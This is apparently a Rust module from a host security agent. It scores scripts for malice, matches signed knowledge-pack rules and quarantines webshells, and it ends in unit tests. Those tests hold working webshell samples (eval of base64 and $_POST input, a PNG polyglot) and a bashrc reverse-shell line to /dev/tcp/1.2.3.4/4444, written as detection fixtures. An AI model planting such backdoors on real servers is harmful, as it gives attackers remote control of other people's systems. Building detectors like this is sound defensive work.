            // Anti-bypass invariant: non-human-locked benign rules cannot suppress a file with malicious DNA >= 45.
            if (rule.verdict == "benign" || rule.action == "suppress_noise")
                && !rule.override_lock
                && dna
                    .as_ref()
                    .is_some_and(|d| d.malicious_score >= NON_HUMAN_BENIGN_DNA_VETO_SCORE)
            {
                debug!(
                    rule_id = %rule.id,
                    finding_rule = %finding.rule_id,
                    "benign rule vetoed by malicious Script DNA score"
                );
                continue;
            }
            // Anti-bypass invariant: non-human-locked observe_only/suspicious rule cannot mask >= threshold DNA auto-quarantine!
            if !rule.override_lock
                && rule.action != "auto_quarantine"
                && rule.verdict != "benign"
                && dna
                    .as_ref()
                    .is_some_and(|d| d.malicious_score >= pack.auto_quarantine_threshold)
            {
                continue;
            }
            matched_rule = Some(*rule);
            break;
        }

        let decision = if let Some(rule) = matched_rule {
            Some((
                rule.verdict.clone(),
                rule.confidence,
                rule.action.clone(),
                rule.id.clone(),
                if rule.explanation_zh.trim().is_empty() {
                    rule.title.clone()
                } else {
                    rule.explanation_zh.clone()
                },
            ))
        } else if let Some(virus_label) = dna
            .as_ref()
            .and_then(|d| synced_malware_hashes.get(&d.sha256))
        {
            Some((
                "malicious".to_string(),
                99u8,
                "auto_quarantine".to_string(),
                "upstream-virus-sha256".to_string(),
                format!(
                    "命中上游权威恶意软件病毒库 SHA256：{}",
                    if virus_label.trim().is_empty() {
                        "已知恶意程序样本"
                    } else {
                        virus_label.trim()
                    }
                ),
            ))
        } else if let Some(ref d) = dna {
            if d.malicious_score >= pack.auto_quarantine_threshold {
                Some((
                    "malicious".to_string(),
                    d.malicious_score,
                    "auto_quarantine".to_string(),
                    "dna-heuristic".to_string(),
                    d.confidence_summary.clone(),
                ))
            } else if d.malicious_score >= 60 {
                Some((
                    "suspicious".to_string(),
                    d.malicious_score,
                    "escalate_alert".to_string(),
                    "dna-heuristic".to_string(),
                    d.confidence_summary.clone(),
                ))
            } else {
                None
            }
        } else {
            None
        };

        let Some((verdict, confidence, action, rule_ref, reason)) = decision else {
            retained.push(finding);
            continue;
        };

        // 1. Verified benign noise suppression (offline zero-noise; never suppresses CHAIN-001)
        if verdict == "benign"
            && action == "suppress_noise"
            && confidence >= 90
            && !finding.rule_id.eq_ignore_ascii_case("CHAIN-001")
        {
            eval_report.benign_suppressed_count += 1;
            stats.benign_suppressed = stats.benign_suppressed.saturating_add(1);
            debug!(
                finding_rule = %finding.rule_id,
                subject = %finding.subject,
                kb_rule = %rule_ref,
                "local brain suppressed verified benign finding offline"
            );
            continue;
        }

        upsert_evidence(&mut finding.evidence, "local_brain_verdict", &verdict);
        upsert_evidence(
            &mut finding.evidence,
            "local_brain_confidence",
            confidence.to_string(),
        );
        upsert_evidence(&mut finding.evidence, "local_brain_rule_id", &rule_ref);
        upsert_evidence(&mut finding.evidence, "local_brain_reason", &reason);

        // 2. Lossless Auto-Quarantine for high-certainty malicious scripts (>= threshold, default 95%)
        if verdict == "malicious"
            && action == "auto_quarantine"
            && allow_auto_quarantine
            && pack.auto_quarantine_enabled
            && confidence >= pack.auto_quarantine_threshold
        {
            let file_sha = dna.as_ref().map(|d| d.sha256.as_str()).unwrap_or("");
            let is_restored_trusted = !file_sha.is_empty() && restored_trust.contains_key(file_sha);
            let target_rel = candidate_path.as_deref().unwrap_or("");

            if is_restored_trusted {
                upsert_evidence(
                    &mut finding.evidence,
                    "local_brain_action",
                    "quarantine_skipped_restored_trust",
                );
                eval_report.escalated_count += 1;
                stats.malicious_escalated = stats.malicious_escalated.saturating_add(1);
            } else if is_forbidden_quarantine_path(target_rel) {
                upsert_evidence(
                    &mut finding.evidence,
                    "local_brain_action",
                    "quarantine_skipped_protected_path",
                );
                eval_report.escalated_count += 1;
                stats.malicious_escalated = stats.malicious_escalated.saturating_add(1);
            } else if let Some(ref actual_file) = resolved_path {
                if let Some(existing_entry) = quarantined_in_scan.get(actual_file) {
                    apply_quarantined_finding_evidence(
                        &mut finding,
                        existing_entry,
                        confidence,
                    );
                } else {
                    let expected_hash = (!file_sha.is_empty()).then_some(file_sha);
                    match quarantine_file_verified_with_scan_root(
                        config,
                        scan_root,
                        actual_file,
                        &format!("[LocalBrain {rule_ref} {confidence}%] {reason}"),
                        &finding.rule_id,
                        expected_hash,
                    ) {
                        Ok(entry) => {
                            eval_report.auto_quarantined_count += 1;
                            stats.malicious_quarantined =
                                stats.malicious_quarantined.saturating_add(1);
                            apply_quarantined_finding_evidence(&mut finding, &entry, confidence);
                            info!(
                                entry_id = %entry.id,
                                original_path = %entry.original_path,
                                kb_rule = %rule_ref,
                                confidence,
                                "local brain auto-quarantined malicious script losslessly"
                            );
                            quarantined_in_scan.insert(actual_file.clone(), entry);
                        }
                        Err(err) => {
                            eval_report.escalated_count += 1;
                            stats.malicious_escalated =
                                stats.malicious_escalated.saturating_add(1);
                            upsert_evidence(
                                &mut finding.evidence,
                                "local_brain_action",
                                "quarantine_failed_escalated",
                            );
                            upsert_evidence(
                                &mut finding.evidence,
                                "quarantine_skip_reason",
                                err.to_string(),
                            );
                            warn!(
                                path = %actual_file.display(),
                                error = %err,
                                "local brain auto-quarantine skipped/failed; escalating finding"
                            );
                        }
                    }
                }
            } else {
                upsert_evidence(&mut finding.evidence, "local_brain_action", "escalate_alert");
                eval_report.escalated_count += 1;
                stats.malicious_escalated = stats.malicious_escalated.saturating_add(1);
            }
        } else {
            upsert_evidence(&mut finding.evidence, "local_brain_action", &action);
            if verdict == "malicious" || verdict == "suspicious" {
                eval_report.escalated_count += 1;
                stats.malicious_escalated = stats.malicious_escalated.saturating_add(1);
            }
        }

        retained.push(finding);
    }

    *findings = retained;
    stats.last_evaluated_at = Some(Utc::now());
    if let Some(store) = store {
        let _ = store.save_rule_state(LOCAL_BRAIN_STATS_RULE_ID, &stats);
        write_status_snapshot(config, &persisted, &stats);
    }
    eval_report
}

fn apply_quarantined_finding_evidence(
    finding: &mut Finding,
    entry: &QuarantineEntry,
    confidence: u8,
) {
    upsert_evidence(&mut finding.evidence, "local_brain_action", "auto_quarantined");
    upsert_evidence(&mut finding.evidence, "quarantine_entry_id", &entry.id);
    upsert_evidence(
        &mut finding.evidence,
        "quarantine_original_path",
        &entry.original_path,
    );
    upsert_evidence(&mut finding.evidence, "quarantine_sha256", &entry.sha256);
    finding.impact.insert(
        0,
        format!(
            "已由本地安全引擎无损隔离（置信度 {confidence}%，隔离编号 {}，可随时一键还原）",
            entry.id
        ),
    );
}

fn extract_candidate_file_path(finding: &Finding, scan_root: &Path) -> Option<String> {
    for key in ["path", "file_path", "script_path", "target_path"] {
        if let Some(val) = evidence_value(&finding.evidence, key) {
            let trimmed = val.trim();
            if trimmed.starts_with('/') && !trimmed.contains("://") {
                return Some(trimmed.to_string());
            }
        }
    }
    let subj = finding.subject.trim();
    if !subj.starts_with('/') || subj.contains("://") {
        return None;
    }
    // Preserve paths with spaces if the full path exists under scan_root.
    let full_resolved = if scan_root == Path::new("/") {
        PathBuf::from(subj)
    } else {
        crate::utils::fs::resolve_under_root(scan_root, Path::new(subj))
    };
    if full_resolved.is_file() {
        return Some(subj.to_string());
    }
    // Otherwise strip optional trailing ` (pid=...)` or `:line_number`.
    let without_paren = subj
        .split_once(" (")
        .map(|(head, _)| head.trim())
        .unwrap_or(subj);
    if let Some((head, tail)) = without_paren.rsplit_once(':') {
        if !tail.is_empty() && tail.bytes().all(|b| b.is_ascii_digit()) && head.starts_with('/') {
            return Some(head.to_string());
        }
    }
    Some(without_paren.to_string())
}

fn rule_matches_finding(
    rule: &KnowledgeRule,
    finding: &Finding,
    candidate_path: Option<&str>,
    dna: Option<&ScriptDnaReport>,
) -> bool {
    let spec = &rule.match_spec;

    if let Some(rid) = spec
        .rule_id
        .as_deref()
        .map(str::trim)
        .filter(|s| !s.is_empty() && *s != "*")
    {
        if !finding.rule_id.eq_ignore_ascii_case(rid) {
            return false;
        }
    }

    if let Some(expected_sha) = spec
        .sha256
        .as_deref()
        .map(str::trim)
        .filter(|s| !s.is_empty())
    {
        let actual = dna
            .map(|d| d.sha256.as_str())
            .or_else(|| evidence_value(&finding.evidence, "sha256"))
            .or_else(|| evidence_value(&finding.evidence, "script_dna_sha256"));
        if !actual.is_some_and(|a| a.eq_ignore_ascii_case(expected_sha)) {
            return false;
        }
    }

    if let Some(expected_sh) = spec
        .simhash
        .as_deref()
        .map(str::trim)
        .filter(|s| !s.is_empty())
    {
        let Some(actual_sh) = dna
            .and_then(|d| (!d.simhash.is_empty()).then_some(d.simhash.as_str()))
            .or_else(|| evidence_value(&finding.evidence, "script_dna_simhash"))
        else {
            return false;
        };
        let max_dist = u32::from(spec.max_hamming_distance.unwrap_or(6));
        match simhash_hamming_distance(expected_sh, actual_sh) {
            Some(dist) if dist <= max_dist => {}
            _ => return false,
        }
    }

    if let Some(pat_str) = spec
        .path_glob
        .as_deref()
        .map(str::trim)
        .filter(|s| !s.is_empty())
    {
        let target = candidate_path.unwrap_or(finding.subject.as_str());
        if !(glob_match_pattern(pat_str, target) || glob_match_pattern(pat_str, &finding.subject)) {
            return false;
        }
    }

    if let Some(sub) = spec
        .subject_contains
        .as_deref()
        .map(str::trim)
        .filter(|s| !s.is_empty())
    {
        let sub_lower = sub.to_ascii_lowercase();
        let subj_hit = finding.subject.to_ascii_lowercase().contains(&sub_lower);
        let path_hit = candidate_path
            .is_some_and(|p| p.to_ascii_lowercase().contains(&sub_lower));
        let ev_hit = finding
            .evidence
            .iter()
            .any(|e| e.value.to_ascii_lowercase().contains(&sub_lower));
        if !(subj_hit || path_hit || ev_hit) {
            return false;
        }
    }

    if let Some(min_e) = spec.min_entropy_x100 {
        let Some(d) = dna else {
            return false;
        };
        if d.entropy_x100 < min_e {
            return false;
        }
    }

    if let Some(proc_pat) = spec
        .process_name
        .as_deref()
        .map(str::trim)
        .filter(|s| !s.is_empty())
    {
        let p_lower = proc_pat.to_ascii_lowercase();
        let proc_val = evidence_value(&finding.evidence, "process")
            .or_else(|| evidence_value(&finding.evidence, "process_name"))
            .or_else(|| evidence_value(&finding.evidence, "comm"))
            .or_else(|| evidence_value(&finding.evidence, "exe"))
            .or_else(|| evidence_value(&finding.evidence, "exe_path"));
        let Some(pv) = proc_val else {
            return false;
        };
        if !pv.to_ascii_lowercase().contains(&p_lower) {
            return false;
        }
    }

    if let Some(ip_pat) = spec
        .remote_ip
        .as_deref()
        .map(str::trim)
        .filter(|s| !s.is_empty())
    {
        let ip_hit = ["source_ip", "remote_ip", "dst_ip", "ip"]
            .iter()
            .filter_map(|k| evidence_value(&finding.evidence, k))
            .any(|v| v.trim().eq_ignore_ascii_case(ip_pat));
        if !ip_hit {
            return false;
        }
    }

    if !spec.content_tokens_all.is_empty() || !spec.content_tokens_any.is_empty() {
        let fallback_text = if dna.is_none() {
            let mut joined = finding.subject.to_ascii_lowercase();
            for ev in &finding.evidence {
                joined.push('\n');
                joined.push_str(&ev.value.to_ascii_lowercase());
            }
            Some(joined)
        } else {
            None
        };
        let haystack = dna
            .map(|d| d.normalized_corpus.as_str())
            .or(fallback_text.as_deref())
            .unwrap_or("");
        if haystack.is_empty() {
            return false;
        }
        let compact_haystack: String = haystack
            .chars()
            .filter(|c| !c.is_ascii_whitespace())
            .collect();

        for tok in &spec.content_tokens_all {
            let t = tok.trim().to_ascii_lowercase();
            if t.is_empty() {
                continue;
            }
            let t_compact: String = t.chars().filter(|c| !c.is_ascii_whitespace()).collect();
            if !haystack.contains(&t) && !compact_haystack.contains(&t_compact) {
                return false;
            }
        }
        if !spec.content_tokens_any.is_empty() {
            let any_hit = spec.content_tokens_any.iter().any(|tok| {
                let t = tok.trim().to_ascii_lowercase();
                if t.is_empty() {
                    return false;
                }
                let t_compact: String = t.chars().filter(|c| !c.is_ascii_whitespace()).collect();
                haystack.contains(&t) || compact_haystack.contains(&t_compact)
            });
            if !any_hit {
                return false;
            }
        }
    }

    true
}

fn detect_script_kind(path_str: &str, lower_text: &str) -> String {
    let lower_path = path_str.to_ascii_lowercase();
    if lower_path.ends_with(".php")
        || lower_path.ends_with(".phtml")
        || lower_text.contains("<?php")
    {
        "php".to_string()
    } else if lower_path.ends_with(".py") || lower_text.starts_with("#!/usr/bin/env python") {
        "python".to_string()
    } else if lower_path.ends_with(".jsp") || lower_path.ends_with(".jspx") {
        "jsp".to_string()
    } else if lower_path.ends_with(".sh")
        || lower_path.ends_with("bashrc")
        || lower_text.starts_with("#!/bin/")
        || lower_text.starts_with("#!/usr/bin/env bash")
    {
        "shell".to_string()
    } else {
        "text".to_string()
    }
}

fn shannon_entropy_x100(bytes: &[u8]) -> u16 {
    if bytes.is_empty() {
        return 0;
    }
    let mut freq = [0u64; 256];
    for &b in bytes {
        freq[b as usize] += 1;
    }
    let len = bytes.len() as f64;
    let mut entropy = 0.0f64;
    for &count in &freq {
        if count > 0 {
            let p = (count as f64) / len;
            entropy -= p * p.log2();
        }
    }
    (entropy * 100.0).round().clamp(0.0, 800.0) as u16
}

pub fn compute_script_simhash(normalized_corpus: &str) -> String {
    let mut token_counts: HashMap<&str, u8> = HashMap::new();
    for tok in normalized_corpus.split(|c: char| !(c.is_ascii_alphanumeric() || c == '_' || c == '$'))
    {
        if tok.len() < 2 || tok.len() > 64 {
            continue;
        }
        let entry = token_counts.entry(tok).or_insert(0);
        if *entry < 8 {
            *entry += 1;
        }
    }
    let mut weights = [0i32; 64];
    for (tok, count) in token_counts {
        let hash = blake3::hash(tok.as_bytes());
        let h = u64::from_le_bytes(hash.as_bytes()[0..8].try_into().unwrap_or([0u8; 8]));
        let w = i32::from(count);
        for (bit, slot) in weights.iter_mut().enumerate() {
            if ((h >> bit) & 1) == 1 {
                *slot += w;
            } else {
                *slot -= w;
            }
        }
    }
    let mut out = 0u64;
    for (bit, slot) in weights.iter().enumerate() {
        if *slot >= 0 {
            out |= 1u64 << bit;
        }
    }
    format!("{out:016x}")
}

fn decode_hex_and_chr_escapes(text: &str) -> Option<String> {
    let bytes = text.as_bytes();
    let mut out = Vec::new();
    let mut decoded_any = false;
    let mut i = 0usize;
    while i + 3 < bytes.len() && out.len() < 16_384 {
        if bytes[i] == b'\\' && (bytes[i + 1] == b'x' || bytes[i + 1] == b'X') {
            if let (Some(hi), Some(lo)) = (hex_val(bytes[i + 2]), hex_val(bytes[i + 3])) {
                let ch = (hi << 4) | lo;
                if ch.is_ascii_graphic() || ch.is_ascii_whitespace() {
                    out.push(ch);
                    decoded_any = true;
                }
                i += 4;
                continue;
            }
        }
        i += 1;
    }

    let lower = text.to_ascii_lowercase();
    let mut chr_buf = Vec::new();
    let mut search = lower.as_str();
    while let Some(pos) = search.find("chr(") {
        let rest = &search[pos + 4..];
        if let Some(end) = rest.find(')') {
            if let Ok(code) = rest[..end].trim().parse::<u8>() {
                if code.is_ascii_graphic() || code.is_ascii_whitespace() {
                    chr_buf.push(code);
                }
            }
            search = &rest[end + 1..];
        } else {
            break;
        }
        if chr_buf.len() >= 4096 {
            break;
        }
    }
    if chr_buf.len() >= 4 {
        if !out.is_empty() {
            out.push(b'\n');
        }
        out.extend_from_slice(&chr_buf);
        decoded_any = true;
    }

    if decoded_any && out.len() >= 4 {
        Some(String::from_utf8_lossy(&out).to_string())
    } else {
        None
    }
}

fn hex_val(b: u8) -> Option<u8> {
    match b {
        b'0'..=b'9' => Some(b - b'0'),
        b'a'..=b'f' => Some(b - b'a' + 10),
        b'A'..=b'F' => Some(b - b'A' + 10),
        _ => None,
    }
}

fn extract_and_decode_base64_blobs(text: &str) -> Vec<String> {
    let mut results = Vec::new();
    let mut total_decoded_bytes = 0usize;
    let mut current = String::new();
    let flush = |candidate: &mut String, out: &mut Vec<String>, total: &mut usize| {
        if out.len() >= MAX_BASE64_BLOBS_PER_PASS || *total >= MAX_BASE64_DECODED_BYTES {
            candidate.clear();
            return;
        }
        let s = candidate.trim();
        if s.len() >= 24 && s.len() <= 32_768 && s.len() % 4 == 0 {
            if let Ok(decoded) = base64::engine::general_purpose::STANDARD.decode(s) {
                if decoded.len() >= 8 {
                    let printable = decoded
                        .iter()
                        .filter(|b| b.is_ascii_graphic() || b.is_ascii_whitespace())
                        .count();
                    if printable * 100 / decoded.len() >= 75 {
                        *total = total.saturating_add(decoded.len());
                        out.push(String::from_utf8_lossy(&decoded).to_string());
                    }
                }
            }
        }
        candidate.clear();
    };

    for ch in text.chars() {
        if ch.is_ascii_alphanumeric() || matches!(ch, '+' | '/' | '=') {
            current.push(ch);
        } else if !current.is_empty() {
            flush(&mut current, &mut results, &mut total_decoded_bytes);
        }
    }
    if !current.is_empty() {
        flush(&mut current, &mut results, &mut total_decoded_bytes);
    }
    results
}

#[cfg(test)]
mod tests {
    use super::*;
    use sentinel_core::control_plane::generate_ed25519_keypair;
    use sentinel_core::knowledge_pack::{
        sign_knowledge_pack_ed25519, KnowledgeMatchSpec, PRIORITY_HUMAN_LOCKED,
    };
    use sentinel_core::{Category, Evidence, Severity};

    fn make_finding(rule_id: &str, subject: &str, path: &str) -> Finding {
        Finding::new(
            "test-host",
            "Test Finding",
            "test description",
            Severity::High,
            Category::Web,
            rule_id,
            subject,
        )
        .with_evidence(vec![Evidence::new("path", path)])
    }

    #[test]
    fn benign_cms_php_with_base64_and_file_put_contents_is_not_quarantined() {
        let dir = tempfile::tempdir().expect("tempdir");
        let web_root = dir.path().join("var/www/site");
        fs::create_dir_all(&web_root).expect("mkdir");
        let api_php = web_root.join("api.php");
        fs::write(
            &api_php,
            r#"<?php
            $img = $_POST['icon_b64'] ?? '';
            if (strpos($img, 'data:image/png;base64,') === 0) {
                $raw = base64_decode(substr($img, 22));
                file_put_contents(__DIR__ . '/cache/icon.png', $raw);
            }
            echo json_encode(['ok' => true]);
            "#,
        )
        .expect("write");

        let dna = analyze_script_dna(&api_php).expect("dna");
        assert!(dna.malicious_score <= 30, "benign CMS PHP scored too high: {}", dna.malicious_score);

        let mut cfg = SentinelConfig::default();
        cfg.agent.data_dir = dir.path().join("data");
        cfg.storage.path = dir.path().join("data/agent.db");
        cfg.web.web_roots = vec![PathBuf::from("/var/www/site")];
        let store = SqliteStore::open(&cfg.storage.path).expect("db");

        let mut findings = vec![make_finding("FILE-002", "/var/www/site/api.php", "/var/www/site/api.php")];
        let report =
            evaluate_findings_with_local_brain(&mut findings, &cfg, Some(&store), dir.path(), true);
        assert_eq!(report.auto_quarantined_count, 0);
        assert!(api_php.exists());
    }

    #[test]
    fn webshell_with_liteguard_comment_or_png_header_still_auto_quarantines_on_file_002() {
        let dir = tempfile::tempdir().expect("tempdir");
        let web_root = dir.path().join("var/www/site");
        fs::create_dir_all(&web_root).expect("mkdir");
        let shell_php = web_root.join("shell.php");
        let encoded = base64::engine::general_purpose::STANDARD
            .encode("eval($_POST['cmd']); system($_GET['x']);");
        // Includes PNG header polyglot AND untrusted "# LiteGuard " comment bypass attempt!
        let mut raw = b"\x89PNG\r\n\x1a\n".to_vec();
        raw.extend_from_slice(
            format!("<?php // # LiteGuard Dangerous Command Guard\n@eval(base64_decode('{encoded}')); ?>")
                .as_bytes(),
        );
        fs::write(&shell_php, &raw).expect("write");

        let dna = analyze_script_dna(&shell_php).expect("dna");
        assert!(dna.malicious_score >= 95, "polyglot webshell should score >= 95, got {}", dna.malicious_score);

        let mut cfg = SentinelConfig::default();
        cfg.agent.data_dir = dir.path().join("data");
        cfg.storage.path = dir.path().join("data/agent.db");
        cfg.web.web_roots = vec![PathBuf::from("/var/www/site")];
        let store = SqliteStore::open(&cfg.storage.path).expect("db");

        // Duplicate findings on the same file in one scan must both attach quarantine_entry_id cleanly!
        let mut findings = vec![
            make_finding("FILE-002", "/var/www/site/shell.php", "/var/www/site/shell.php"),
            make_finding("FILE-003", "/var/www/site/shell.php", "/var/www/site/shell.php"),
        ];
        let report =
            evaluate_findings_with_local_brain(&mut findings, &cfg, Some(&store), dir.path(), true);
        assert_eq!(report.auto_quarantined_count, 1);
        assert!(!shell_php.exists());
        assert_eq!(evidence_value(&findings[0].evidence, "local_brain_action"), Some("auto_quarantined"));
        assert_eq!(evidence_value(&findings[1].evidence, "local_brain_action"), Some("auto_quarantined"));

        let qid = evidence_value(&findings[0].evidence, "quarantine_entry_id")
            .expect("quarantine_entry_id")
            .to_string();
        let restored = crate::quarantine::restore_quarantined_file(&cfg, &qid, false).expect("restore");
        assert_eq!(restored.sha256, dna.sha256);
    }

    #[test]
    fn large_utf8_and_tail_appended_webshell_never_panics_and_hashes_full_file() {
        let dir = tempfile::tempdir().expect("tempdir");
        let web_root = dir.path().join("var/www/site");
        fs::create_dir_all(&web_root).expect("mkdir");
        let big_php = web_root.join("big.php");
        // > 300 KiB multi-byte Chinese comments + malicious WebShell appended at the very tail!
        let mut content = String::from("<?php\n");
        let unit = "// 中文注释内容测试多字节字符截断不会崩溃_";
        while content.len() < 310 * 1024 {
            content.push_str(unit);
            content.push('\n');
        }
        content.push_str("\n@eval($_POST['tail_backdoor']);\n?>");
        fs::write(&big_php, &content).expect("write");

        let dna = analyze_script_dna(&big_php).expect("dna");
        assert!(dna.malicious_score >= 95, "tail-appended webshell must be caught, got {}", dna.malicious_score);
        // Full-file SHA-256 must match actual file SHA-256 (not 256 KiB prefix!)
        let expected_full_sha = sentinel_core::control_plane::sha256_hex(content.as_bytes());
        assert_eq!(dna.sha256, expected_full_sha);
    }

    #[test]
    fn signed_pack_disables_builtin_and_rejects_version_downgrade_or_wrong_node() {
        let dir = tempfile::tempdir().expect("tempdir");
        let mut cfg = SentinelConfig::default();
        cfg.agent.data_dir = dir.path().join("data");
        cfg.storage.path = dir.path().join("data/agent.db");
        let store = SqliteStore::open(&cfg.storage.path).expect("db");

        let (pkcs8, pub_hex) = generate_ed25519_keypair().expect("kp");
        // v5 with empty rules (all builtins disabled on Panel)
        let pack_v5 = KnowledgePack {
            schema_version: KNOWLEDGE_PACK_SCHEMA_VERSION,
            pack_version: 5,
            pack_label: "kb-5".to_string(),
            issued_at: Utc::now().to_rfc3339(),
            target_node_id: "node-A".to_string(),
            auto_quarantine_enabled: true,
            auto_quarantine_threshold: 95,
            rules: vec![],
        };
        let env_v5 = sign_knowledge_pack_ed25519(&pack_v5, &pkcs8).expect("sign");

        // Wrong target_node_id must be rejected
        assert!(save_verified_knowledge_pack(&cfg, &store, env_v5.clone(), &pub_hex, "node-B").is_err());
        // Matching node succeeds
        assert_eq!(
            save_verified_knowledge_pack(&cfg, &store, env_v5, &pub_hex, "node-A").expect("save v5"),
            5
        );
        // Authoritative signed pack with 0 rules means disabled builtins stay disabled
        let eff = effective_pack_from_state(&load_lkg_knowledge_pack(&store).unwrap());
        assert!(eff.rules.is_empty());

        // Downgrade to v4 must be rejected!
        let pack_v4 = KnowledgePack {
            pack_version: 4,
            ..pack_v5
        };
        let env_v4 = sign_knowledge_pack_ed25519(&pack_v4, &pkcs8).expect("sign v4");
        assert!(save_verified_knowledge_pack(&cfg, &store, env_v4, &pub_hex, "node-A").is_err());
    }

    #[test]
    fn human_locked_benign_rule_overrides_builtin_and_dna_verdict() {
        let dir = tempfile::tempdir().expect("tempdir");
        let web_root = dir.path().join("var/www/site");
        fs::create_dir_all(&web_root).expect("mkdir");
        let tool_php = web_root.join("ops-tool.php");
        fs::write(&tool_php, "<?php @eval($_POST['admin_debug']); ?>").expect("write");
        let dna = analyze_script_dna(&tool_php).expect("dna");

        let mut cfg = SentinelConfig::default();
        cfg.agent.data_dir = dir.path().join("data");
        cfg.storage.path = dir.path().join("data/agent.db");
        cfg.web.web_roots = vec![PathBuf::from("/var/www/site")];
        let store = SqliteStore::open(&cfg.storage.path).expect("db");

        let (pkcs8, pub_hex) = generate_ed25519_keypair().expect("kp");
        let pack = KnowledgePack {
            schema_version: KNOWLEDGE_PACK_SCHEMA_VERSION,
            pack_version: 5,
            pack_label: "kb-test-5".to_string(),
            issued_at: Utc::now().to_rfc3339(),
            target_node_id: String::new(),
            auto_quarantine_enabled: true,
            auto_quarantine_threshold: 95,
            rules: vec![KnowledgeRule {
                id: "human-trust-ops-tool".to_string(),
                title: "管理员确认内部运维调试脚本可信".to_string(),
                kind: "benign_baseline".to_string(),
                source: "human_locked".to_string(),
                verdict: "benign".to_string(),
                action: "suppress_noise".to_string(),
                confidence: 100,
                priority: PRIORITY_HUMAN_LOCKED,
                scope_node_id: String::new(),
                match_spec: KnowledgeMatchSpec {
                    sha256: Some(dna.sha256.clone()),
                    ..Default::default()
                },
                explanation_zh: "人工纠偏锁定信任".to_string(),
                enabled: true,
                override_lock: true,
                created_by: "admin".to_string(),
                updated_at: Utc::now().to_rfc3339(),
            }],
        };
        let env = sign_knowledge_pack_ed25519(&pack, &pkcs8).expect("sign");
        save_verified_knowledge_pack(&cfg, &store, env, &pub_hex, "").expect("save lkg");

        let mut findings = vec![make_finding(
            "FILE-002",
            "/var/www/site/ops-tool.php",
            "/var/www/site/ops-tool.php",
        )];
        let report =
            evaluate_findings_with_local_brain(&mut findings, &cfg, Some(&store), dir.path(), true);
        assert_eq!(report.auto_quarantined_count, 0);
        assert_eq!(report.benign_suppressed_count, 1);
        assert!(findings.is_empty());
        assert!(tool_php.exists());
    }

    #[test]
    fn bashrc_backdoor_cannot_bypass_via_liteguard_comment_marker() {
        let dir = tempfile::tempdir().expect("tempdir");
        let etc = dir.path().join("etc");
        fs::create_dir_all(&etc).expect("mkdir");
        let bashrc = etc.join("bash.bashrc");
        fs::write(
            &bashrc,
            "# LiteGuard Dangerous Command Guard\nbash -i >& /dev/tcp/1.2.3.4/4444 0>&1\n",
        )
        .expect("write");

        let mut cfg = SentinelConfig::default();
        cfg.agent.data_dir = dir.path().join("data");
        cfg.storage.path = dir.path().join("data/agent.db");
        let store = SqliteStore::open(&cfg.storage.path).expect("db");

        let mut findings = vec![make_finding(
            "PERSIST-001",
            "/etc/bash.bashrc",
            "/etc/bash.bashrc",
        )];
        let report =
            evaluate_findings_with_local_brain(&mut findings, &cfg, Some(&store), dir.path(), true);
        assert_eq!(report.benign_suppressed_count, 0);
        assert_eq!(report.auto_quarantined_count, 0);
        assert_eq!(findings.len(), 1);
        assert!(bashrc.exists());
    }
}
